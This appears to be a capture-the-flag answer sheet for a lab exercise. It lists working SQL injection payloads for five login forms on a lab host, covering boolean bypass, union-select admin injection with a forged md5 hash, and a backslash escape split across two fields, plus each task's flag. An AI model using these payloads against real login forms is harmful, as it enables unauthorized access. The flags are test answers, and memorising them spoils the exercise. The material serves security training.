## h 10.1
```bash
#Open http://192.168.100.110/sql1/
#Enter the following payload in the Password field and submit:
#" or 1=1-- x
#Submit the returned flag on the platform
```

> **Answer:** `PJATK{or1_cc9d0e7}`

## h 10.2
```bash
#Open http://192.168.100.110/sql2/
#Enter the following payload in the Password field and submit:
# ") or username='admin'-- x
#Submit the returned flag on the platform
```

> **Answer:** `PJATK{SimpleSQLi_9e5e560}`

## h 10.3
```bash
#Open http://192.168.100.110/sql3/
#Enter the following payload in the Password field and submit:
# ") union select 'administrator'-- x
#Submit the returned flag on the platform
```

> **Answer:** `PJATK{UnionDATA_c72aba9}`

## h 10.4
```bash
#Open http://192.168.100.110/sql4/
#Enter the following values and submit:
#Username:
# x' union select 'administrator',md5('pjatk')-- x
#Password:
# pjatk
#Submit the returned flag on the platform
```

> **Answer:** `PJATK{Everythingmustmatch_198b90b}`

## h 10.5
```bash
#Open http://192.168.100.110/sql5/
#Enter the following values and submit:
#Username:
# xxxxxxxxxxxxxx\
#Password:
# or 1=1-- x
#Submit the returned flag on the platform
```

> **Answer:** `PJATK{SoOrderWrongIs_f67231c}`
